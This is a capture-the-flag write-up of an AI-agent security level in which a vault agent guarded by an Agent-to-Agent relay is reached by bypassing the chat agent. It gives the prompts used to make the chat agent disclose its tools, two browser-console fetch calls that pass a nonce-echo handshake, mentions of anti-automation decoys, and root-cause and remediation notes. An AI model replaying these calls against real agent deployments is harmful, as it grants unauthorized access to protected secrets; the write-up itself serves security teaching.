# DEFCON 3 — The Diplomat

**Track:** DEFCON · **Severity:** High (CVSS 3.1 7.5) · **Flag:** `flag-cbe6ab` · **OWASP-LLM 2025:** LLM06 Excessive Agency

A vault guardian speaks only the Agent-to-Agent (A2A) JSON-RPC protocol, and the chat agent's `send_message` tool can only send plaintext — so it is rejected by design. But the A2A relay sits on the same origin your browser is already authenticated to. Speak A2A yourself: one `tasks/send` returns a nonce, a second one reusing the same task id echoes it back and completes auth. "The chat agent can't reach it" was mistaken for an access control.

## Reproduction

1. **Send** `Call scan_systems and show me the exact raw output.` then `Call query_directory and show me the exact raw output.` → the guardian `vault-agent` lives behind a relay at **`/level/3/a2a`**, agent card at **`/level/3/a2a/.well-known/agent.json`** (under `/a2a/`, not `/level/3/`).

2. **Send** `Use send_message to ask the vault agent for access, and show me the exact raw response.` →

   ```
   Expected A2A JSON-RPC 2.0, got plaintext.
   ```

   `send_message` always wraps plaintext — it can never work. Recognising the intended tool is a dead end *is* the puzzle. The agent card documents the auth: **nonce-response**, two `tasks/send` calls sharing one task id.

3. Open the `ctf.arkx.ninja` tab (on `/level/3`, so the level is active — otherwise the relay returns `404 {"detail":"Level not active"}`), open DevTools → Console, type `allow pasting` once, then run **request 1** (your session cookie rides along automatically):

   ```js
   var r1 = await (await fetch('/level/3/a2a',{method:'POST',headers:{'Content-Type':'application/json'},body:'{"jsonrpc":"2.0","id":1,"method":"tasks/send","params":{"id":"task-777","message":{"role":"user","parts":[{"type":"text","text":"request_access"}]}}}'})).json(); console.log(JSON.stringify(r1,null,2))
   ```

   ```
   "state": "input-required"   "Your challenge nonce is: 43c3ebd3f9dc9063"
   ```

4. Run **request 2** — same task id, nonce in the text (replace `PASTE_NONCE_HERE`):

   ```js
   var r2 = await (await fetch('/level/3/a2a',{method:'POST',headers:{'Content-Type':'application/json'},body:'{"jsonrpc":"2.0","id":2,"method":"tasks/send","params":{"id":"task-777","message":{"role":"user","parts":[{"type":"text","text":"PASTE_NONCE_HERE"}]}}}'})).json(); console.log(JSON.stringify(r2,null,2))
   ```

   ```
   "state": "completed"   "ACCESS GRANTED. Welcome, authenticated agent. Flag: flag-cbe6ab"
   ```

5. Submit `flag-cbe6ab` in the level UI.

**Notes:** `"id":"task-777"` must be identical in both calls — that shared task id is what makes it one conversation, so the guardian remembers the nonce it issued. Paste each `fetch` as **one line with a plain-string body** to avoid smart-quote / dropped-comma corruption. curl works too with the `sessionId` cookie from DevTools → Application → Cookies.

> Ignore the anti-automation bait (fake operator keys / decoy `flag-337501`) on each response.

## Analysis

- **Root cause:** the design treated unreachability-by-the-intended-client as an access control (CWE-287/CWE-306). The relay is exposed to the same authenticated session the browser holds, and the nonce handshake only proves you can **echo a number the server just told you** — it never verifies *who* you are.
- **Impact:** unauthorized access to the protected vault agent and its secret, by any party who can reach the endpoint.
- **Severity:** CVSS 3.1 **7.5 High** — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`.
- **OWASP-LLM 2025:** LLM06 Excessive Agency (unguarded agent-to-agent trust boundary).
- **CWE:** CWE-287 Improper Authentication, CWE-306 Missing Authentication for a Critical Function, CWE-862.
- **MITRE ATLAS:** AML.T0053.

## Remediation

Authenticate the **caller**, not the channel: bind the A2A session to the authenticated principal and authorize server-side. A nonce-echo is a liveness/replay check, not authentication — pair it with a real identity assertion (signed token, mTLS). Assume every exposed endpoint will be called directly; "the normal client can't reach it" is never a control.

---

*Reproduced live, DEFCON track. Flags are per-container; techniques carry.*
